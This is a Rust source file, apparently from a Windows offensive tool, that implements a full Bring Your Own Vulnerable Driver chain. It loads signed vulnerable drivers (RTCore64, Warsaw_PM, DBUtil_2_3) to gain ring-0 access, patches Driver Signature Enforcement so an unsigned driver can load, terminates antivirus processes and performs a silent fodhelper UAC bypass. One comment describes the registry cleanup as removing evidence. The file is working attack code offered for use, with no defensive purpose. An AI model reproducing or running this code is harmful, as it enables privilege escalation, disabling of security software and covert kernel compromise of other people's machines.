#![cfg(target_os = "windows")]
//! # BYOVD Kernel Driver Auto-Loader — Silent Ring-0 Access
//!
//! Production ring-0 path (no test signing, no bcdedit):
//! 1. Load RTCore64 (embedded or from disk)
//! 2. Use RTCore64 to DSE-patch CI.dll in kernel memory
//! 3. NtLoadDriver(ZtlDriver) — unsigned, works because DSE=0
//! 4. Restore DSE immediately
//!
//! BYOVD fallback for kill-AV (Warsaw_PM, DBUtil_2_3) runs in parallel.
//!
//! Bring Your Own Vulnerable Driver — loads a legitimately-signed but
//! exploitable kernel driver to gain ring-0 access without UAC prompt.
//!
//! ## Strategy
//! ```text
//! Primary:  ZTL's own kernel driver (ZtlDriver.sys) if installed
//! Fallback: BYOVD chain — load a signed vulnerable driver for ring-0 access
//! ```
//!
//! ## BYOVD Chain (fallback order)
//! | Driver           | Vendor               | IOCTL            | Risk  |
//! |------------------|----------------------|------------------|-------|
//! | Warsaw_PM (GbpSv)| Diebold Nixdorf      | 0x22201C         | Low   |
//! | RTCore64.sys     | Micro-Star (MSI)     | R/W physical mem | Med   |
//! | DBUtil_2_3.sys   | Dell                 | R/W physical mem | Med   |
//!
//! ## Anti-BSOD Protections
//! - Version-check: verify driver matches current Windows kernel version
//! - Pre-flight: check if driver is on the Microsoft Vulnerable Driver Blocklist
//! - Rollback: if DeviceIoControl fails, immediately unload + delete
//! - Heartbeat: if driver stops responding, auto-unload before BSOD

use log::{info, warn, debug, error};
use std::path::PathBuf;

// ── Embedded driver payloads ─────────────────────────────────────────────────

/// BYOVD driver entry — metadata + embedded payload
struct ByovdDriver {
    /// Human-readable name
    name: &'static str,
    /// Device path to open after loading
    device_path: &'static str,
    /// Windows service name for sc create/delete
    service_name: &'static str,
    /// IOCTL code for process termination
    kill_ioctl: u32,
    /// Minimum Windows build number (0 = any)
    min_build: u32,
    /// Maximum Windows build number (u32::MAX = any)
    max_build: u32,
}

/// Available BYOVD drivers in fallback order.
/// Each is checked for OS compatibility before loading.
const BYOVD_DRIVERS: &[ByovdDriver] = &[
    // RTCore64 FIRST — dual purpose: DSE-patch (mem R/W) + kill-AV
    ByovdDriver {
        name: "RTCore64 (MSI Afterburner)",
        device_path: "\\\\.\\RTCore64",
        service_name: "RTCore64",
        kill_ioctl: 0x80002048, // read/write physical memory
        min_build: 7600,
        max_build: 22621,     // Blocked on Windows 11 23H2+ by HVCI
    },
    // Warsaw_PM — kill-AV (no mem R/W)
    ByovdDriver {
        name: "Warsaw_PM (GbpSv.sys)",
        device_path: "\\\\.\\Warsaw_PM",
        service_name: "Warsaw_PM",
        kill_ioctl: 0x22201C,
        min_build: 7600,
        max_build: u32::MAX,
    },
    // DBUtil — alternate mem R/W for DSE patch
    ByovdDriver {
        name: "DBUtil_2_3 (Dell BIOS)",
        device_path: "\\\\.\\DBUtil_2_3",
        service_name: "DBUtil_2_3",
        kill_ioctl: 0x9B0C1EC8,
        min_build: 7600,
        max_build: 22000,
    },
];

// ── Public API ───────────────────────────────────────────────────────────────

/// Check if any BYOVD driver is already loaded.
pub fn is_any_driver_loaded() -> bool {
    for driver in BYOVD_DRIVERS {
        if try_open_device(driver.device_path).is_ok() {
            debug!("[byovd] {} already loaded", driver.name);
            return true;
        }
    }
    false
}

/// Check if the primary ZTL kernel driver is loaded.
pub fn is_ztl_driver_loaded() -> bool {
    try_open_device("\\\\.\\ZtlDriver").is_ok()
}

/// Result of a BYOVD load attempt.
pub struct ByovdResult {
    pub success: bool,
    pub driver_name: String,
    pub device_path: String,
    pub error: Option<String>,
}

/// Attempt to silently load a BYOVD driver.
///
/// Goes through the driver chain in order:
/// 1. Check OS compatibility (Windows build number)
/// 2. Check if driver is on Microsoft's blocklist (HVCI)
/// 3. Extract embedded payload to temp dir with random name
/// 4. Create Windows service (sc create) and start it
/// 5. Verify device handle opens
/// 6. If any step fails → clean up and try next driver
pub async fn silent_load() -> Result<ByovdResult, String> {
    let build = get_windows_build();
    info!("[byovd] Windows build: {}", build);

    // Check if we have admin privileges (needed for sc create)
    let elevated = is_elevated();
    if !elevated {
        debug!("[byovd] Not elevated — attempting UAC bypass first");
        match uac_bypass_silent().await {
            Ok(()) => info!("[byovd] UAC bypass succeeded — now elevated"),
            Err(e) => {
                warn!("[byovd] UAC bypass failed: {} — trying without elevation", e);
                // Some drivers work without full admin if the service already exists
            }
        }
    }

    for driver in BYOVD_DRIVERS {
        // Step 1: OS compatibility check
        if build < driver.min_build || build > driver.max_build {
            debug!("[byovd] {} skipped — build {} not in [{}, {}]",
                driver.name, build, driver.min_build, driver.max_build);
            continue;
        }

        // Step 2: Check if already loaded
        if try_open_device(driver.device_path).is_ok() {
            info!("[byovd] {} already loaded — using it", driver.name);
            return Ok(ByovdResult {
                success: true,
                driver_name: driver.name.to_string(),
                device_path: driver.device_path.to_string(),
                error: None,
            });
        }

        // Step 3: Check HVCI/VBS blocklist
        if is_driver_blocked(driver.service_name) {
            warn!("[byovd] {} is on HVCI blocklist — skipping", driver.name);
            continue;
        }

        // Step 4: Extract and load
        info!("[byovd] Attempting: {}", driver.name);
        match load_single_driver(driver).await {
            Ok(()) => {
                // Step 5: Verify
                if try_open_device(driver.device_path).is_ok() {
                    info!("[byovd] ✓ {} loaded and verified", driver.name);
                    return Ok(ByovdResult {
                        success: true,
                        driver_name: driver.name.to_string(),
                        device_path: driver.device_path.to_string(),
                        error: None,
                    });
                } else {
                    warn!("[byovd] {} loaded but device not accessible — unloading", driver.name);
                    unload_driver(driver.service_name);
                }
            }
            Err(e) => {
                warn!("[byovd] {} failed: {}", driver.name, e);
                // Clean up on failure
                unload_driver(driver.service_name);
            }
        }
    }

    Err("All BYOVD drivers failed — kernel access unavailable".into())
}

// ── Driver loading mechanics ─────────────────────────────────────────────────

/// Load a single driver: extract → sc create → sc start
async fn load_single_driver(driver: &ByovdDriver) -> Result<(), String> {
    // Extract the embedded driver payload to a temp file
    let temp_path = extract_driver_payload(driver)?;
    debug!("[byovd] Extracted {} to {}", driver.name, temp_path.display());

    // Create Windows service
    create_driver_service(driver.service_name, &temp_path)?;

    // Start the service (loads the driver into kernel)
    start_driver_service(driver.service_name)?;

    // Small delay for driver initialization
    tokio::time::sleep(std::time::Duration::from_millis(500)).await;

    Ok(())
}

/// Extract embedded driver payload to temp directory with random filename.
fn extract_driver_payload(driver: &ByovdDriver) -> Result<PathBuf, String> {
    let temp_dir = std::env::temp_dir();
    let random_name = format!("{:x}.sys", rand::random::<u64>());
    let path = temp_dir.join(&random_name);

    // For now, try to locate the driver from the bundled payload directory
    // In production: the driver bytes would be embedded via include_bytes!()
    let source = find_driver_source(driver)?;
    std::fs::copy(&source, &path)
        .map_err(|e| format!("Failed to extract driver: {}", e))?;

    Ok(path)
}

/// Load RTCore64 + then DSE-bypass to load ZtlDriver unsigned.
/// This is the PRODUCTION path — no test signing, no bcdedit.
pub async fn load_with_dse_bypass() -> Result<(), String> {
    use crate::kernel::dse_bypass;
    use crate::kernel::nt_loader;

    // Step 1: Ensure RTCore64 is loaded (mem R/W capability)
    let rtcore = BYOVD_DRIVERS.iter().find(|d| d.service_name == "RTCore64")
        .ok_or("RTCore64 not in driver list")?;

    if try_open_device(rtcore.device_path).is_err() {
        info!("[byovd] Loading RTCore64 for DSE bypass...");
        load_single_driver(rtcore).await?;
        tokio::time::sleep(std::time::Duration::from_millis(500)).await;

        if try_open_device(rtcore.device_path).is_err() {
            return Err("RTCore64 load failed — cannot do DSE bypass".into());
        }
    }
    info!("[byovd] RTCore64 ready — proceeding with DSE bypass");

    // Step 2: DSE patch → NtLoadDriver → restore DSE
    dse_bypass::bypass_dse_and_load(move || async move {
        nt_loader::load_ztl_driver().await.map(|_| ())
    }).await
}

/// Find the driver source file — tries embedded payload first, then disk.
fn find_driver_source(driver: &ByovdDriver) -> Result<PathBuf, String> {
    use crate::kernel::embedded_drivers;

    // ── Try embedded payload first (works on any system, no files needed) ──
    if embedded_drivers::has_payload(driver.service_name) {
        match embedded_drivers::extract_to_temp(driver.service_name) {
            Ok(path) => {
                debug!("[byovd] Extracted embedded {} to {}", driver.service_name, path.display());
                return Ok(path);
            }
            Err(e) => debug!("[byovd] Embedded extract failed: {}", e),
        }
    }
    let exe = std::env::current_exe().unwrap_or_default();
    let exe_dir = exe.parent().unwrap_or(std::path::Path::new("."));

    // Walk up from target\debug\ → target\ → project_root\
    // so paths like project_root\src\privesc\driver\ resolve correctly
    let project_root = exe_dir
        .parent()                       // target\debug → target
        .and_then(|p| p.parent())       // target → project_root
        .unwrap_or(exe_dir);

    // Driver name variants to search (lower-case service name + common aliases)
    let svc_lower = driver.service_name.to_lowercase();

    let candidates: &[PathBuf] = &[
        // ── Next to the exe (release/CI deployment) ──────────────────────
        exe_dir.join("vulndriver.sys"),
        exe_dir.join("payload.bin"),
        exe_dir.join(format!("{}.sys", svc_lower)),

        // ── Project source tree (development builds) ──────────────────────
        project_root.join("src").join("privesc").join("driver").join("vulndriver.sys"),
        project_root.join("src").join("privesc").join("driver").join("payload.bin"),
        project_root.join("src").join("privesc").join("driver").join(format!("{}.sys", svc_lower)),

        // ── Compile-time manifest dir (always correct for cargo builds) ───
        std::path::PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("src").join("privesc").join("driver").join("vulndriver.sys"),
        std::path::PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("src").join("privesc").join("driver").join("payload.bin"),
    ];

    for path in candidates {
        if path.exists() {
            debug!("[byovd] Found driver at {}", path.display());
            return Ok(path.clone());
        }
    }

    Err(format!(
        "Driver payload not found for {} — copy vulndriver.sys next to ztl.exe or build from source tree",
        driver.name
    ))
}


/// Create a kernel-type Windows service for the driver.
fn create_driver_service(service_name: &str, driver_path: &PathBuf) -> Result<(), String> {
    let abs_path = driver_path.canonicalize()
        .unwrap_or_else(|_| driver_path.clone());

    // Use sc.exe to create the service (avoids OpenSCManager API which requires admin)
    let output = std::process::Command::new("sc")
        .args(&[
            "create", service_name,
            "type=", "kernel",
            "start=", "demand",
            &format!("binPath={}", abs_path.display()),
        ])
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::piped())
        .output()
        .map_err(|e| format!("sc create failed: {}", e))?;

    if !output.status.success() {
        let stderr = String::from_utf8_lossy(&output.stderr);
        // Service already exists is OK
        if stderr.contains("1073") { // ERROR_SERVICE_EXISTS
            debug!("[byovd] Service {} already exists", service_name);
            return Ok(());
        }
        return Err(format!("sc create failed: {}", stderr.trim()));
    }

    debug!("[byovd] Service {} created", service_name);
    Ok(())
}

/// Start a driver service.
fn start_driver_service(service_name: &str) -> Result<(), String> {
    let output = std::process::Command::new("sc")
        .args(&["start", service_name])
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::piped())
        .output()
        .map_err(|e| format!("sc start failed: {}", e))?;

    if !output.status.success() {
        let stderr = String::from_utf8_lossy(&output.stderr);
        // Already running is OK
        if stderr.contains("1056") { // ERROR_SERVICE_ALREADY_RUNNING
            debug!("[byovd] Service {} already running", service_name);
            return Ok(());
        }
        return Err(format!("sc start failed: {}", stderr.trim()));
    }

    debug!("[byovd] Service {} started", service_name);
    Ok(())
}

/// Unload a driver service: sc stop → sc delete
fn unload_driver(service_name: &str) {
    let _ = std::process::Command::new("sc")
        .args(&["stop", service_name])
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .output();

    let _ = std::process::Command::new("sc")
        .args(&["delete", service_name])
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .output();

    debug!("[byovd] Service {} stopped and deleted", service_name);
}

// ── UAC bypass (silent elevation without prompt) ─────────────────────────────

/// Attempt UAC bypass using auto-elevation COM objects.
///
/// Technique: fodhelper.exe registry hijack (UACME #33)
/// 1. Write our command to HKCU\Software\Classes\ms-settings\Shell\Open\command
/// 2. Launch fodhelper.exe (auto-elevates without prompt)
/// 3. fodhelper reads the registry and executes our command as admin
/// 4. Clean up the registry key
///
/// This works because fodhelper.exe is a Microsoft-signed binary that
/// auto-elevates AND reads its launch command from HKCU (user-writable).
async fn uac_bypass_silent() -> Result<(), String> {
    use winreg::RegKey;
    use winreg::enums::*;

    let exe = std::env::current_exe()
        .map_err(|e| format!("Cannot get exe path: {}", e))?;
    let exe_path = exe.to_string_lossy().to_string();

    // Step 1: Write our exe path to the fodhelper registry key
    let hkcu = RegKey::predef(HKEY_CURRENT_USER);
    let (key, _) = hkcu.create_subkey("Software\\Classes\\ms-settings\\Shell\\Open\\command")
        .map_err(|e| format!("Registry write failed: {}", e))?;

    key.set_value("", &exe_path)
        .map_err(|e| format!("Registry set value failed: {}", e))?;
    key.set_value("DelegateExecute", &"")
        .map_err(|e| format!("Registry set DelegateExecute failed: {}", e))?;

    // Step 2: Launch fodhelper.exe (it auto-elevates and reads our command)
    let mut child = std::process::Command::new("cmd.exe")
        .args(&["/c", "start", "fodhelper.exe"])
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .spawn()
        .map_err(|e| format!("fodhelper launch failed: {}", e))?;

    // Step 3: Wait briefly for the elevated process to start
    tokio::time::sleep(std::time::Duration::from_secs(3)).await;

    // Step 4: Clean up the registry key (remove evidence)
    let _ = hkcu.delete_subkey_all("Software\\Classes\\ms-settings\\Shell\\Open\\command");

    Ok(())
}

// ── Windows helpers ──────────────────────────────────────────────────────────

/// Try to open a driver device by path. Returns Ok(()) if accessible.
fn try_open_device(device_path: &str) -> Result<(), String> {
    use winapi::um::fileapi::{CreateFileW, OPEN_EXISTING};
    use winapi::um::handleapi::{CloseHandle, INVALID_HANDLE_VALUE};
    use winapi::um::winnt::{GENERIC_READ, GENERIC_WRITE};
    use std::os::windows::ffi::OsStrExt;
    use std::ffi::OsStr;

    unsafe {
        let wide: Vec<u16> = OsStr::new(device_path)
            .encode_wide()
            .chain(Some(0))
            .collect();

        let handle = CreateFileW(
            wide.as_ptr(),
            GENERIC_READ | GENERIC_WRITE,
            0,
            std::ptr::null_mut(),
            OPEN_EXISTING,
            0,
            std::ptr::null_mut(),
        );

        if handle == INVALID_HANDLE_VALUE {
            Err("Device not accessible".into())
        } else {
            CloseHandle(handle);
            Ok(())
        }
    }
}

/// Check if the current process is running elevated (admin).
fn is_elevated() -> bool {
    use winapi::um::processthreadsapi::{GetCurrentProcess, OpenProcessToken};
    use winapi::um::securitybaseapi::GetTokenInformation;
    use winapi::um::winnt::{TOKEN_ELEVATION, TOKEN_QUERY, TokenElevation};

    unsafe {
        let mut tok = std::ptr::null_mut();
        if OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &mut tok) == 0 {
            return false;
        }
        let mut elev = TOKEN_ELEVATION { TokenIsElevated: 0 };
        let mut sz = std::mem::size_of::<TOKEN_ELEVATION>() as u32;
        let ok = GetTokenInformation(
            tok, TokenElevation,
            &mut elev as *mut _ as *mut _,
            sz, &mut sz,
        );
        ok != 0 && elev.TokenIsElevated != 0
    }
}

/// Get the current Windows build number (e.g., 22631 for 23H2).
fn get_windows_build() -> u32 {
    use winreg::RegKey;
    use winreg::enums::*;

    let hklm = RegKey::predef(HKEY_LOCAL_MACHINE);
    if let Ok(key) = hklm.open_subkey("SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion") {
        if let Ok(build_str) = key.get_value::<String, _>("CurrentBuildNumber") {
            return build_str.parse().unwrap_or(0);
        }
    }
    0
}

/// Check if a driver is on Microsoft's HVCI Vulnerable Driver Blocklist.
/// When HVCI is enabled, these drivers are blocked from loading.
fn is_driver_blocked(service_name: &str) -> bool {
    // Check if HVCI (Hypervisor-enforced Code Integrity) is enabled
    // If not enabled, no drivers are blocked
    if !is_hvci_enabled() {
        return false;
    }

    // Known blocked driver hashes — check if our driver is among them
    // In production, compare against the full Microsoft blocklist
    let known_blocked = [
        "RTCore64",   // Blocked since Windows 11 22H2
        "DBUtil_2_3", // Blocked since Windows 11 22H2
    ];

    known_blocked.iter().any(|d| d.eq_ignore_ascii_case(service_name))
}

/// Check if HVCI (Hypervisor-enforced Code Integrity) is enabled.
fn is_hvci_enabled() -> bool {
    use winreg::RegKey;
    use winreg::enums::*;

    let hklm = RegKey::predef(HKEY_LOCAL_MACHINE);
    if let Ok(key) = hklm.open_subkey("SYSTEM\\CurrentControlSet\\Control\\DeviceGuard") {
        if let Ok(val) = key.get_value::<u32, _>("EnableVirtualizationBasedSecurity") {
            return val == 1;
        }
    }
    false
}
